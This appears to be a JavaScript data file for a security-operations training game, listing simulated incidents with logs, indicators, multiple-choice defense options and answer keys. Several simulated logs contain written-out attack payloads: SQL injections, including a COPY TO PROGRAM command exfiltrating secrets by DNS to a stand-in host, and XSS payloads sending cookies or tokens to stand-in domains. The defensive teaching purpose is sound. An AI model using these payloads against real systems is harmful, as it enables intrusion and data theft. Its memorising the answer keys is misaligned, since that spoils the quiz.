import {
  ATTACK_TYPES,
  DIFFICULTY_LEVELS,
  SEVERITY_LEVELS,
  SOC_NODES,
} from '../models/MatchHistory.js';

export const SOC_NODE_METADATA = {
  authGateway: {
    id: 'authGateway',
    name: 'Auth Gateway',
    shortName: 'AUTH-GW',
    role: 'SSO, OAuth2, MFA & IAM credential verification',
  },
  coreDatabase: {
    id: 'coreDatabase',
    name: 'Core Database',
    shortName: 'CORE-DB',
    role: 'Primary customer & telemetry relational cluster',
  },
  edgeFirewall: {
    id: 'edgeFirewall',
    name: 'Edge Firewall',
    shortName: 'EDGE-FW',
    role: 'L3/L7 WAF, DDoS scrubbing & ingress filtering',
  },
  mailRelay: {
    id: 'mailRelay',
    name: 'Mail Relay',
    shortName: 'MAIL-MX',
    role: 'Corporate SMTP gateway, SPF/DKIM/DMARC & quarantine',
  },
};

export const DEFENSE_ACTIONS = {
  QUARANTINE_PHISH_DOMAIN: {
    id: 'QUARANTINE_PHISH_DOMAIN',
    label: 'Quarantine & Block Sender Domain',
    category: 'Mail Security',
    description: 'Purge matching inbox messages, enforce DMARC reject, and block lookalike domain.',
  },
  REVOKE_STOLEN_SESSION: {
    id: 'REVOKE_STOLEN_SESSION',
    label: 'Revoke Tokens & Reset MFA',
    category: 'Identity & Access',
    description: 'Invalidate active OAuth/session tokens and enforce hardware MFA re-enrollment.',
  },
  PARAMETERIZE_SQL_QUERY: {
    id: 'PARAMETERIZE_SQL_QUERY',
    label: 'Enforce Parameterized Queries & WAF Block',
    category: 'Database Security',
    description: 'Patch dynamic SQL concatenation with prepared statements and drop injection payloads.',
  },
  ISOLATE_DB_REPLICA: {
    id: 'ISOLATE_DB_REPLICA',
    label: 'Restrict DB Egress & Rotate Secrets',
    category: 'Database Security',
    description: 'Block unauthorized outbound DB connections and rotate service credentials immediately.',
  },
  ENABLE_CSP_SANITIZATION: {
    id: 'ENABLE_CSP_SANITIZATION',
    label: 'Enforce Strict CSP & Output Encoding',
    category: 'Application Security',
    description: 'Deploy Content-Security-Policy nonces and context-aware HTML/JS escaping.',
  },
  PURGE_STORED_PAYLOAD: {
    id: 'PURGE_STORED_PAYLOAD',
    label: 'Sanitize Stored DOM & Invalidate Cookies',
    category: 'Application Security',
    description: 'Strip persisted script tags from records and cycle HttpOnly session cookies.',
  },
  ACTIVATE_SYN_SCRUBBING: {
    id: 'ACTIVATE_SYN_SCRUBBING',
    label: 'Enable Edge Rate-Limit & SYN Scrubbing',
    category: 'Network Defense',
    description: 'Activate BGP/anycast scrubbing, SYN cookies, and per-ASN adaptive rate limits.',
  },
  DEPLOY_WAF_CHALLENGE: {
    id: 'DEPLOY_WAF_CHALLENGE',
    label: 'Trigger L7 WAF Proof-of-Work Challenge',
    category: 'Network Defense',
    description: 'Apply behavioral bot fingerprinting and automated L7 HTTP flood mitigation.',
  },
  LOCK_ACCOUNT_GEO_MFA: {
    id: 'LOCK_ACCOUNT_GEO_MFA',
    label: 'Enforce Adaptive Lockout & Block Offending IPs',
    category: 'Identity & Access',
    description: 'Rate-limit credential sprays, quarantine rogue IPs, and require step-up MFA.',
  },
  DISABLE_LEGACY_AUTH: {
    id: 'DISABLE_LEGACY_AUTH',
    label: 'Disable Legacy Basic Auth Endpoints',
    category: 'Identity & Access',
    description: 'Block non-MFA legacy IMAP/SMTP/XML-RPC password endpoints across gateway.',
  },
};

export const CURATED_INCIDENTS = [
  
  {
    id: 'phish-beg-1',
    difficulty: 'Beginner',
    attackType: 'Phishing',
    targetNode: 'mailRelay',
    severity: 'MEDIUM',
    title: 'Spoofed Microsoft 365 Password Expiry Notice',
    logPayload: [
      '2026-12-02T09:14:22Z SMTP-IN [MAIL-MX-01] from=<security-alert@micros0ft-support.com>',
      'SPF=FAIL (185.220.101.44 not authorized) DKIM=NONE DMARC=FAIL',
      'Subject: "URGENT: Your Corporate SSO Password Expires in 2 Hours"',
      'Embedded URL: https://login-micros0ft-corp.com/oauth/verify?user=finance-lead',
      'Delivered-To: 18 corporate mailboxes in Finance & Payroll',
    ].join('\n'),
    indicators: [
      'Typosquatted domain micros0ft-support.com using zero instead of o',
      'SPF=FAIL and DMARC=FAIL from untrusted external IP 185.220.101.44',
      'Urgency lure directing users to an external credential-harvesting domain',
    ],
    optionIds: [
      'QUARANTINE_PHISH_DOMAIN',
      'ACTIVATE_SYN_SCRUBBING',
      'PARAMETERIZE_SQL_QUERY',
      'ENABLE_CSP_SANITIZATION',
    ],
    correctActionId: 'QUARANTINE_PHISH_DOMAIN',
    aiExplanation:
      'The SMTP telemetry confirms an external credential-harvesting phishing campaign. Failed SPF/DMARC checks combined with a typosquatted sender domain require immediate quarantine across all 18 inboxes and domain blocking at the mail relay.',
    mitigationTip:
      'Enforce DMARC p=reject, mark external senders clearly in mail clients, and deploy phishing-resistant FIDO2 WebAuthn passkeys.',
    hint: 'Inspect the SPF/DKIM/DMARC headers and sender domain spelling on the Mail Relay.',
  },
  {
    id: 'phish-beg-2',
    difficulty: 'Beginner',
    attackType: 'Phishing',
    targetNode: 'mailRelay',
    severity: 'HIGH',
    title: 'Invoice Macro Attachment from Spoofed Vendor',
    logPayload: [
      '2026-12-02T09:21:05Z MAIL-GW [ALERT] Attachment="Q4_Wire_Invoice_9821.docm"',
      'Reply-To: accounts@acme-payments-portal.ru (Display: "ACME Billing Dept")',
      'YARA Match: VBA_AutoOpen_PowerShell_EncodedCommand',
      'Target Recipients: ap-team@cybershield.local (4 analysts)',
    ].join('\n'),
    indicators: [
      'Display name spoofing mismatched with Reply-To .ru domain',
      'Macro-enabled .docm attachment triggering encoded PowerShell YARA rule',
      'Targeting Accounts Payable staff with urgent wire transfer pretext',
    ],
    optionIds: [
      'QUARANTINE_PHISH_DOMAIN',
      'DEPLOY_WAF_CHALLENGE',
      'LOCK_ACCOUNT_GEO_MFA',
      'ISOLATE_DB_REPLICA',
    ],
    correctActionId: 'QUARANTINE_PHISH_DOMAIN',
    aiExplanation:
      'This spear-phishing email carries a weaponized .docm macro payload attempting PowerShell execution. Quarantining the message and blocking the spoofing domain prevents endpoint execution before users open the attachment.',
    mitigationTip:
      'Block Office macros from the internet via Group Policy / ASR rules and strip .docm attachments at the secure email gateway.',
    hint: 'Look at the attachment extension (.docm) and Reply-To mismatch.',
  },
  {
    id: 'phish-int-1',
    difficulty: 'Intermediate',
    attackType: 'Phishing',
    targetNode: 'authGateway',
    severity: 'HIGH',
    title: 'OAuth Consent Phishing App Requesting Mail.ReadWrite',
    logPayload: [
      '2026-12-02T10:04:19Z AUTH-GW [OAUTH-AUDIT] User=elena.vance@cybershield.local',
      'Granted third-party app "DocuSign PDF Viewer Pro" (AppID=9f2a-malicious)',
      'Requested Scopes: Mail.ReadWrite, Files.Read.All, offline_access',
      'Referrer: https://cdn-viewer-share.net/auth/callback | Token Issued=TRUE',
    ].join('\n'),
    indicators: [
      'Unverified external OAuth app requesting excessive Mail.ReadWrite & offline_access scopes',
      'Token already issued to attacker infrastructure without password theft',
      'Suspicious non-corporate callback URL cdn-viewer-share.net',
    ],
    optionIds: [
      'REVOKE_STOLEN_SESSION',
      'QUARANTINE_PHISH_DOMAIN',
      'ACTIVATE_SYN_SCRUBBING',
      'ENABLE_CSP_SANITIZATION',
    ],
    correctActionId: 'REVOKE_STOLEN_SESSION',
    aiExplanation:
      'In an illicit OAuth consent attack, no password is needed because the user granted refresh tokens (`offline_access`) directly to a malicious app. You must immediately revoke the issued OAuth tokens and reset session/MFA state.',
    mitigationTip:
      'Restrict OAuth app consent to verified publishers and require admin approval for high-privilege Microsoft Graph/Google Workspace scopes.',
    hint: 'A token has already been issued via OAuth consent—quarantining emails alone will not revoke active tokens.',
  },
  {
    id: 'phish-adv-1',
    difficulty: 'Advanced',
    attackType: 'Phishing',
    targetNode: 'authGateway',
    severity: 'CRITICAL',
    title: 'AiTM Reverse-Proxy Phishing Bypassing Push MFA',
    logPayload: [
      '2026-12-02T11:30:44Z AUTH-GW [IDP-RISK] User=cto@cybershield.local',
      'Login Flow: TOTP/Push MFA succeeded -> Session Cookie replayed 3s later',
      'Orig-IP: 203.0.113.19 (Corporate Laptop) -> Proxy-Relay-IP: 45.142.212.88 (AS209854)',
      'User-Agent anomaly: Headless Evilginx3 TLS fingerprint JA3=e7d705a3286e19ea42f587b344ee6865',
    ].join('\n'),
    indicators: [
      'Adversary-in-the-Middle (AiTM) proxy signature (Evilginx3 JA3 fingerprint)',
      'Valid session cookie replayed immediately from offshore ASN 45.142.212.88',
      'Standard MFA push was bypassed because the reverse proxy captured the session cookie',
    ],
    optionIds: [
      'REVOKE_STOLEN_SESSION',
      'DISABLE_LEGACY_AUTH',
      'QUARANTINE_PHISH_DOMAIN',
      'DEPLOY_WAF_CHALLENGE',
    ],
    correctActionId: 'REVOKE_STOLEN_SESSION',
    aiExplanation:
      'Adversary-in-the-Middle phishing proxies intercept credentials AND session cookies in real time, bypassing push MFA. Immediate session token revocation and MFA re-binding cuts off the hijacked cookie.',
    mitigationTip:
      'Enforce domain-bound FIDO2/WebAuthn hardware keys and Conditional Access token protection, which cannot be replayed by reverse proxies.',
    hint: 'Session cookie replay from an AiTM proxy means an active authenticated session is already compromised.',
  },

  
  {
    id: 'sqli-beg-1',
    difficulty: 'Beginner',
    attackType: 'SQLi',
    targetNode: 'coreDatabase',
    severity: 'HIGH',
    title: 'Classic UNION SELECT Extraction on Product Search',
    logPayload: [
      '2026-12-02T09:42:11Z EDGE-WAF -> CORE-DB [HTTP GET /api/catalog?category=hardware]',
      "Query Executed: SELECT id, name, price FROM items WHERE category='hardware' UNION SELECT 1,username,password_hash FROM users--'",
      'DB Response: 200 OK | Rows Returned: 148 | Source IP: 198.51.100.77',
    ].join('\n'),
    indicators: [
      'Unescaped single quote breaking out of SQL string literal',
      'UNION SELECT clause exfiltrating username and password_hash columns from users table',
      'Query returned 148 rows with HTTP 200 indicating successful injection',
    ],
    optionIds: [
      'PARAMETERIZE_SQL_QUERY',
      'ENABLE_CSP_SANITIZATION',
      'ACTIVATE_SYN_SCRUBBING',
      'QUARANTINE_PHISH_DOMAIN',
    ],
    correctActionId: 'PARAMETERIZE_SQL_QUERY',
    aiExplanation:
      'String concatenation in the SQL query allowed the attacker to append a UNION SELECT statement and dump user credentials. Switching to parameterized prepared statements plus blocking the SQLi pattern at the WAF neutralizes the flaw.',
    mitigationTip:
      'Always use parameterized queries or ORM bind variables, never string interpolation, and apply least-privilege DB roles.',
    hint: 'Look at the raw SQL string concatenation containing UNION SELECT.',
  },
  {
    id: 'sqli-beg-2',
    difficulty: 'Beginner',
    attackType: 'SQLi',
    targetNode: 'coreDatabase',
    severity: 'MEDIUM',
    title: 'Boolean Tautology Authentication Bypass on Admin Form',
    logPayload: [
      '2026-12-02T09:55:02Z AUTH-API -> CORE-DB [POST /legacy/admin-login]',
      "Payload: username=admin' OR '1'='1'-- &password=anything",
      "SQL Trace: SELECT * FROM admins WHERE user='admin' OR '1'='1'--' AND pass='...'",
      'Result: Authenticated as superadmin (ID=1) from 91.132.147.20',
    ].join('\n'),
    indicators: [
      "Boolean tautology `'1'='1'` forcing WHERE clause to evaluate TRUE",
      'Double-dash SQL comment `--` truncating password check',
      'Unauthorized login as superadmin ID=1',
    ],
    optionIds: [
      'PARAMETERIZE_SQL_QUERY',
      'PURGE_STORED_PAYLOAD',
      'DEPLOY_WAF_CHALLENGE',
      'DISABLE_LEGACY_AUTH',
    ],
    correctActionId: 'PARAMETERIZE_SQL_QUERY',
    aiExplanation:
      'An unparameterized login query allowed a classic OR 1=1 SQL injection bypass. Enforcing parameterized queries prevents user input from altering SQL syntax.',
    mitigationTip:
      'Parameterize all authentication queries and retire legacy endpoints that bypass modern ORM safeguards.',
    hint: "The payload `admin' OR '1'='1'--` manipulates SQL query logic directly.",
  },
  {
    id: 'sqli-int-1',
    difficulty: 'Intermediate',
    attackType: 'SQLi',
    targetNode: 'coreDatabase',
    severity: 'HIGH',
    title: 'Time-Based Blind SQLi Probing Customer Records',
    logPayload: [
      '2026-12-02T10:18:37Z CORE-DB [SLOW-QUERY-LOG] Duration=5012ms',
      "Endpoint: GET /api/orders?sort=created_at,(SELECT CASE WHEN (SUBSTRING(api_key,1,1)='s') THEN pg_sleep(5) ELSE 0 END)",
      'Pattern: 42 sequential requests spaced 5.0s apart from 104.244.73.12',
    ].join('\n'),
    indicators: [
      'PostgreSQL `pg_sleep(5)` injected into dynamic ORDER BY parameter',
      'Conditional character-by-character extraction via 5-second timing side-channel',
      'ORDER BY identifiers cannot be bound as standard SQL values without allowlisting',
    ],
    optionIds: [
      'PARAMETERIZE_SQL_QUERY',
      'ACTIVATE_SYN_SCRUBBING',
      'REVOKE_STOLEN_SESSION',
      'LOCK_ACCOUNT_GEO_MFA',
    ],
    correctActionId: 'PARAMETERIZE_SQL_QUERY',
    aiExplanation:
      'Time-based blind SQL injection uses `pg_sleep(5)` inside an unvalidated `sort` parameter to infer secrets bit by bit. Enforcing strict query parameterization / column allowlisting and WAF SQLi blocking halts the extraction.',
    mitigationTip:
      'For dynamic ORDER BY or table names where bind parameters cannot apply, strictly map input against a static allowlist.',
    hint: 'Repeated 5012ms `pg_sleep(5)` queries reveal a blind SQL injection timing oracle.',
  },
  {
    id: 'sqli-adv-1',
    difficulty: 'Advanced',
    attackType: 'SQLi',
    targetNode: 'coreDatabase',
    severity: 'CRITICAL',
    title: 'Out-of-Band DNS Exfiltration via Stacked Query & COPY PROGRAM',
    logPayload: [
      '2026-12-02T11:45:09Z CORE-DB [ALERT] Superuser role active on web pool!',
      "Payload: '; DROP TABLE IF EXISTS tmp_out; COPY (SELECT secret FROM vault_keys) TO PROGRAM 'nslookup $(cat).exfil.evil-c2.org';--",
      'Outbound DNS lookup observed from DB host 10.20.4.15 -> exfil.evil-c2.org',
    ].join('\n'),
    indicators: [
      'Stacked query invoking PostgreSQL `COPY ... TO PROGRAM` OS command execution',
      'Active outbound DNS exfiltration from database subnet to `exfil.evil-c2.org`',
      'Application DB pool running with excessive superuser privileges',
    ],
    optionIds: [
      'ISOLATE_DB_REPLICA',
      'ENABLE_CSP_SANITIZATION',
      'DEPLOY_WAF_CHALLENGE',
      'QUARANTINE_PHISH_DOMAIN',
    ],
    correctActionId: 'ISOLATE_DB_REPLICA',
    aiExplanation:
      'This critical SQLi escalated to database OS command execution (`COPY TO PROGRAM`) and live out-of-band exfiltration of `vault_keys`. Immediate DB egress isolation and secret rotation are essential to stop data theft before patching the query.',
    mitigationTip:
      'Never run application database connections as superuser, block outbound internet/DNS egress from DB subnets, and rotate exposed vault secrets.',
    hint: 'Secrets have already reached `COPY ... TO PROGRAM` with outbound DNS exfiltration—contain the DB network & secrets first!',
  },

  
  {
    id: 'xss-beg-1',
    difficulty: 'Beginner',
    attackType: 'XSS',
    targetNode: 'edgeFirewall',
    severity: 'MEDIUM',
    title: 'Reflected XSS via Unencoded Search Query Parameter',
    logPayload: [
      '2026-12-02T09:12:40Z EDGE-FW [WAF-LOG] GET /search?q=%3Cscript%3Efetch(%27https://collect.bad.tld/?c=%27%2Bdocument.cookie)%3C/script%3E',
      'Response Content-Type: text/html | X-Content-Type-Options: missing',
      'CSP Header: NOT SET | Unescaped `q` echoed inside <h1>Results for ...</h1>',
    ].join('\n'),
    indicators: [
      'URL-encoded `<script>` payload exfiltrating `document.cookie`',
      'Server echoes `q` directly into HTML response without encoding',
      'Missing Content-Security-Policy header permits inline script execution',
    ],
    optionIds: [
      'ENABLE_CSP_SANITIZATION',
      'PARAMETERIZE_SQL_QUERY',
      'ACTIVATE_SYN_SCRUBBING',
      'LOCK_ACCOUNT_GEO_MFA',
    ],
    correctActionId: 'ENABLE_CSP_SANITIZATION',
    aiExplanation:
      'Reflected XSS executes arbitrary JavaScript when unencoded query parameters render inside HTML. Enforcing context-aware output encoding alongside a strict Content-Security-Policy stops inline script execution.',
    mitigationTip:
      'Auto-escape template expressions (Angular sanitizes HTML bindings by default—never use `bypassSecurityTrustHtml` on untrusted data) and enforce strict CSP.',
    hint: 'Missing CSP and unencoded `<script>` tag reflected in HTML response.',
  },
  {
    id: 'xss-beg-2',
    difficulty: 'Beginner',
    attackType: 'XSS',
    targetNode: 'edgeFirewall',
    severity: 'HIGH',
    title: 'Event-Handler XSS Bypassing Naive <script> Filter',
    logPayload: [
      '2026-12-02T09:38:15Z EDGE-FW [APP-TRACE] POST /tickets/comment',
      'Payload: <img src="x" onerror="new Image().src=\'https://xss-drop.net/steal?t=\'+localStorage.getItem(\'jwt\')">',
      'Naive regex filter stripped `<script>` only; `onerror` handler rendered verbatim.',
    ].join('\n'),
    indicators: [
      'Inline `onerror` event handler payload bypassing naive `<script>` blocklist',
      'Attempting to exfiltrate JWT token from browser `localStorage`',
      'Requires HTML sanitization + strict CSP disabling inline event handlers',
    ],
    optionIds: [
      'ENABLE_CSP_SANITIZATION',
      'DISABLE_LEGACY_AUTH',
      'ISOLATE_DB_REPLICA',
      'QUARANTINE_PHISH_DOMAIN',
    ],
    correctActionId: 'ENABLE_CSP_SANITIZATION',
    aiExplanation:
      'Blocklisting only `<script>` fails against HTML event attributes like `<img onerror=...>`. Strict CSP (no `unsafe-inline`) paired with proper HTML sanitization blocks all inline event-handler execution.',
    mitigationTip:
      'Use an allowlist HTML sanitizer like DOMPurify when rich text is needed, and forbid `unsafe-inline` in CSP script-src.',
    hint: 'An `<img onerror=...>` handler bypassed a naive tag filter and executes inline JS.',
  },
  {
    id: 'xss-int-1',
    difficulty: 'Intermediate',
    attackType: 'XSS',
    targetNode: 'coreDatabase',
    severity: 'HIGH',
    title: 'Stored XSS Worm Persisted in Analyst Profile Bio',
    logPayload: [
      '2026-12-02T10:31:50Z CORE-DB [AUDIT] Stored payload detected in `profiles.bio` (UserID=409)',
      'Payload: <svg onload="fetch(\'/api/admin/promote\',{method:\'POST\',credentials:\'include\'})">',
      'Affected Views: 37 admins already loaded the infected profile page in the last 10m',
    ].join('\n'),
    indicators: [
      'Stored `<svg onload=...>` payload saved inside persistent database field',
      'Executes authenticated CSRF-like POST to `/api/admin/promote` inside victim browsers',
      '37 administrators already viewed the poisoned profile record',
    ],
    optionIds: [
      'PURGE_STORED_PAYLOAD',
      'ACTIVATE_SYN_SCRUBBING',
      'PARAMETERIZE_SQL_QUERY',
      'DISABLE_LEGACY_AUTH',
    ],
    correctActionId: 'PURGE_STORED_PAYLOAD',
    aiExplanation:
      'Because the XSS payload is persisted in `profiles.bio` and has already executed inside admin browsers, you must purge/sanitize the stored DOM records AND invalidate exposed session cookies immediately.',
    mitigationTip:
      'Sanitize inputs before rendering, enforce HttpOnly/SameSite cookies, and add re-authentication for privileged actions.',
    hint: 'The payload is already persisted in `profiles.bio` and viewed by 37 admins.',
  },
  {
    id: 'xss-adv-1',
    difficulty: 'Advanced',
    attackType: 'XSS',
    targetNode: 'edgeFirewall',
    severity: 'CRITICAL',
    title: 'DOM-Based Prototype Pollution Leading to Stealthy XSS',
    logPayload: [
      '2026-12-02T11:51:04Z EDGE-FW [RUM-TELEMETRY] URL Fragment Hijack',
      'URL: /dashboard#__proto__[innerHTML]=%3Ciframe%20srcdoc%3D%22%3Cscript%20src%3Dhttps://evil.cdn/hook.js%3E%3C/script%3E%22%3E',
      'Client router merged parsed hash params into widget config object; 12 active sessions loaded `evil.cdn/hook.js`.',
    ].join('\n'),
    indicators: [
      'Prototype pollution via `__proto__[innerHTML]` in client-side hash parser',
      'Injected `iframe srcdoc` loading external script `evil.cdn/hook.js`',
      'Multiple active sessions compromised; requires DOM sanitization & session rotation',
    ],
    optionIds: [
      'PURGE_STORED_PAYLOAD',
      'DEPLOY_WAF_CHALLENGE',
      'LOCK_ACCOUNT_GEO_MFA',
      'ISOLATE_DB_REPLICA',
    ],
    correctActionId: 'PURGE_STORED_PAYLOAD',
    aiExplanation:
      'Prototype pollution corrupted client widget defaults into executing an external script hook for active users. Sanitizing polluted state/DOM sinks and invalidating active session cookies stops ongoing session hijacking while deploying CSP/code fixes.',
    mitigationTip:
      'Reject `__proto__`, `constructor`, and `prototype` keys in deep-merge utilities, use `Object.create(null)` maps, and enforce strict CSP `script-src`.',
    hint: 'Active client sessions already loaded `evil.cdn/hook.js` via DOM injection.',
  },

  
  {
    id: 'ddos-beg-1',
    difficulty: 'Beginner',
    attackType: 'DDoS',
    targetNode: 'edgeFirewall',
    severity: 'HIGH',
    title: 'Volumetric TCP SYN Flood Exhausting Edge State Table',
    logPayload: [
      '2026-12-02T09:19:03Z EDGE-FW [NETFLOW] Interface eth0 RX=48.2 Gbps (Baseline 1.4 Gbps)',
      'Half-open TCP SYN queue utilization: 99.8% | SYN-ACK retransmissions spiking',
      'Source IPs: 112,400 spoofed /24 prefixes targeting Port 443',
    ].join('\n'),
    indicators: [
      'Massive 48.2 Gbps volumetric spike compared to 1.4 Gbps baseline',
      'Half-open TCP SYN table at 99.8% capacity across 112,400 spoofed IPs',
      'Classic L4 TCP SYN flood exhausting firewall connection state',
    ],
    optionIds: [
      'ACTIVATE_SYN_SCRUBBING',
      'PARAMETERIZE_SQL_QUERY',
      'QUARANTINE_PHISH_DOMAIN',
      'REVOKE_STOLEN_SESSION',
    ],
    correctActionId: 'ACTIVATE_SYN_SCRUBBING',
    aiExplanation:
      'A 112k-source TCP SYN flood exhausts connection-tracking tables at L4. Activating upstream SYN scrubbing, SYN cookies, and edge rate-limiting drops spoofed half-open handshakes without dropping legitimate traffic.',
    mitigationTip:
      'Enable `tcp_syncookies`, place stateless anycast DDoS scrubbing in front of stateful firewalls, and size SYN backlog queues appropriately.',
    hint: 'Notice the half-open TCP SYN queue saturation at 99.8% and 48 Gbps traffic spike.',
  },
  {
    id: 'ddos-beg-2',
    difficulty: 'Beginner',
    attackType: 'DDoS',
    targetNode: 'edgeFirewall',
    severity: 'MEDIUM',
    title: 'UDP Memcached / NTP Amplification Flood on Ingress',
    logPayload: [
      '2026-12-02T09:49:18Z EDGE-FW [PACKET-CAP] Inbound UDP flood src_port=11211 & 123',
      'Packet Rate: 9.4 Mpps | Average Payload: 1400 bytes | Amplification Factor ~50x',
      'Edge link saturation causing 32% packet loss to legitimate API clients',
    ].join('\n'),
    indicators: [
      'Inbound UDP amplification traffic originating from ports 11211 (Memcached) and 123 (NTP)',
      '9.4 million packets/sec saturating ingress bandwidth',
      'Requires upstream scrubbing & UDP edge filtering',
    ],
    optionIds: [
      'ACTIVATE_SYN_SCRUBBING',
      'ENABLE_CSP_SANITIZATION',
      'LOCK_ACCOUNT_GEO_MFA',
      'PURGE_STORED_PAYLOAD',
    ],
    correctActionId: 'ACTIVATE_SYN_SCRUBBING',
    aiExplanation:
      'Reflected UDP amplification floods must be mitigated as close to the network edge/ISP scrubber as possible using anycast scrubbing and ingress UDP port rate-limiting.',
    mitigationTip:
      'Work with upstream scrubbing providers to drop non-essential UDP ports (like 11211) via BGP Flowspec before traffic hits your edge.',
    hint: 'UDP reflection from ports 11211 and 123 is saturating network bandwidth at L3/L4.',
  },
  {
    id: 'ddos-int-1',
    difficulty: 'Intermediate',
    attackType: 'DDoS',
    targetNode: 'edgeFirewall',
    severity: 'HIGH',
    title: 'HTTP/2 Rapid Reset L7 Flood Targeting Search API',
    logPayload: [
      '2026-12-02T10:25:12Z EDGE-FW [L7-PROXY] 380,000 req/s on GET /api/search?q=*',
      'Connections terminate immediately via HTTP/2 RST_STREAM before server replies',
      'TLS handshake valid; CPU on app backend at 96%; JA4 botnet fingerprint clustered across 8,200 cloud VPS IPs',
    ].join('\n'),
    indicators: [
      '380k req/s hitting expensive `/api/search` endpoint over valid TLS',
      'HTTP/2 `RST_STREAM` flood (Rapid Reset CVE-2023-44487 pattern)',
      'Distributed across 8,200 cloud VPS IPs bypassing simple L4 IP blocks',
    ],
    optionIds: [
      'DEPLOY_WAF_CHALLENGE',
      'QUARANTINE_PHISH_DOMAIN',
      'DISABLE_LEGACY_AUTH',
      'ISOLATE_DB_REPLICA',
    ],
    correctActionId: 'DEPLOY_WAF_CHALLENGE',
    aiExplanation:
      'Because this is an application-layer (L7) HTTP/2 flood using valid TLS sessions across thousands of VPS IPs, deploying an L7 WAF behavioral/proof-of-work challenge and capping RST_STREAM bursts stops automated bots while keeping humans online.',
    mitigationTip:
      'Patch HTTP/2 stacks against Rapid Reset, enforce per-connection concurrent stream caps, and place expensive search routes behind WAF bot mitigation + caching.',
    hint: 'Valid TLS + HTTP/2 `RST_STREAM` targeting `/api/search` is an L7 application flood.',
  },
  {
    id: 'ddos-adv-1',
    difficulty: 'Advanced',
    attackType: 'DDoS',
    targetNode: 'coreDatabase',
    severity: 'CRITICAL',
    title: 'Cache-Busting L7 Botnet Exhausting Database Connection Pool',
    logPayload: [
      '2026-12-02T11:39:55Z CORE-DB [POOL-CRITICAL] Active connections 500/500 (Queue=4,100)',
      'EDGE-FW passes through: GET /api/reports?nocache=rand_981273 (Bypassing CDN)',
      'Headless Chrome headless-bot signature executing 95,000 uncached heavy JOIN queries/min',
    ].join('\n'),
    indicators: [
      'Random `nocache=` query strings intentionally bypassing CDN edge cache',
      'Headless browser botnet triggering heavy DB JOIN queries until pool hits 500/500',
      'Requires L7 WAF bot challenge at the edge to stop bot traffic reaching DB',
    ],
    optionIds: [
      'DEPLOY_WAF_CHALLENGE',
      'PARAMETERIZE_SQL_QUERY',
      'REVOKE_STOLEN_SESSION',
      'ACTIVATE_SYN_SCRUBBING',
    ],
    correctActionId: 'DEPLOY_WAF_CHALLENGE',
    aiExplanation:
      'L7 cache-busting floods look like normal HTTPS requests at L4, so SYN scrubbing will not stop them. Triggering L7 WAF behavioral proof-of-work challenges strips headless bots at the edge and restores the DB connection pool.',
    mitigationTip:
      'Ignore unknown query parameters in CDN cache keys, put rate limits on report endpoints, and enforce L7 bot challenges under load.',
    hint: 'Headless bots are bypassing CDN cache via `nocache=` over valid HTTPS.',
  },

  
  {
    id: 'brute-beg-1',
    difficulty: 'Beginner',
    attackType: 'BruteForce',
    targetNode: 'authGateway',
    severity: 'MEDIUM',
    title: 'High-Velocity Dictionary Attack on SSH & Admin Portal',
    logPayload: [
      '2026-12-02T09:27:08Z AUTH-GW [SSHD/PORTAL] 14,820 failed logins in 90 seconds',
      'Target Account: root, admin, sysop | Source IP: 185.156.73.54',
      'Account lockout threshold: DISABLED | Rate limiting: NONE',
    ].join('\n'),
    indicators: [
      '14,820 failed authentication attempts from single IP 185.156.73.54 in 90s',
      'Enumerating standard administrative accounts (root, admin, sysop)',
      'Missing lockout and rate-limiting controls',
    ],
    optionIds: [
      'LOCK_ACCOUNT_GEO_MFA',
      'ACTIVATE_SYN_SCRUBBING',
      'ENABLE_CSP_SANITIZATION',
      'PARAMETERIZE_SQL_QUERY',
    ],
    correctActionId: 'LOCK_ACCOUNT_GEO_MFA',
    aiExplanation:
      'A high-velocity single-IP dictionary attack requires immediate IP blocking, adaptive lockout/rate limiting, and enforcing MFA on administrative portals.',
    mitigationTip:
      'Disable password-based SSH root login in favor of SSH keys/bastion SSO and enforce fail2ban/adaptive rate limits.',
    hint: 'Single IP firing 14,820 password guesses at admin accounts with no lockout.',
  },
  {
    id: 'brute-beg-2',
    difficulty: 'Beginner',
    attackType: 'BruteForce',
    targetNode: 'authGateway',
    severity: 'HIGH',
    title: 'Credential Stuffing Wave Using Leaked Breach Combo List',
    logPayload: [
      '2026-12-02T09:58:41Z AUTH-GW [LOGIN-AUDIT] 6,200 distinct username/password pairs tested',
      'Hit rate: 4.1% valid credentials matched across 254 employee accounts!',
      'User-Agent: python-requests/2.32.3 | Origin: Residential proxy pool (31 countries)',
    ].join('\n'),
    indicators: [
      '6,200 unique email:password pairs from breached credential dumps (4.1% hit rate)',
      'Automated `python-requests` client rotating through residential proxies',
      '254 accounts matched valid passwords—high takeover risk without MFA/lockout',
    ],
    optionIds: [
      'LOCK_ACCOUNT_GEO_MFA',
      'QUARANTINE_PHISH_DOMAIN',
      'PURGE_STORED_PAYLOAD',
      'ISOLATE_DB_REPLICA',
    ],
    correctActionId: 'LOCK_ACCOUNT_GEO_MFA',
    aiExplanation:
      'Credential stuffing replays leaked passwords from third-party breaches. Because 4.1% matched, you must block the attack wave, enforce adaptive lockout/step-up MFA, and force password resets for matched accounts.',
    mitigationTip:
      'Screen passwords against HaveIBeenPwned/breached-password lists on login and mandate MFA across all accounts.',
    hint: 'Unique email/password pairs with a 4.1% match rate indicates credential stuffing.',
  },
  {
    id: 'brute-int-1',
    difficulty: 'Intermediate',
    attackType: 'BruteForce',
    targetNode: 'authGateway',
    severity: 'HIGH',
    title: 'Low-and-Slow Password Spray Evading 5-Attempt Lockout',
    logPayload: [
      '2026-12-02T10:42:17Z AUTH-GW [SIEM-CORRELATION] Password="Winter2026!" tried across 1,850 users',
      'Attempts per account: 1 per 45 minutes (Evades 5-attempt lockout timer)',
      '2 accounts authenticated successfully from anomalous Tor exit nodes',
    ].join('\n'),
    indicators: [
      'Password spraying tests 1 common password across 1,850 accounts to avoid per-user lockout',
      '2 successful logins detected from Tor exit nodes',
      'Requires behavioral geo/risk lockout + mandatory step-up MFA + blocking offending IPs',
    ],
    optionIds: [
      'LOCK_ACCOUNT_GEO_MFA',
      'DEPLOY_WAF_CHALLENGE',
      'ENABLE_CSP_SANITIZATION',
      'ACTIVATE_SYN_SCRUBBING',
    ],
    correctActionId: 'LOCK_ACCOUNT_GEO_MFA',
    aiExplanation:
      'Low-and-slow password spraying bypasses naive per-account lockout counters by trying one seasonal password across thousands of users. Adaptive IP/geo risk policies, Tor exit blocking, and step-up MFA stop both the spray and the two compromised logins.',
    mitigationTip:
      'Monitor distinct-account-per-IP failure ratios in SIEM rather than only per-user failure counts, and ban top seasonal passwords.',
    hint: 'One password ("Winter2026!") tested slowly across 1,850 accounts is a classic password spray.',
  },
  {
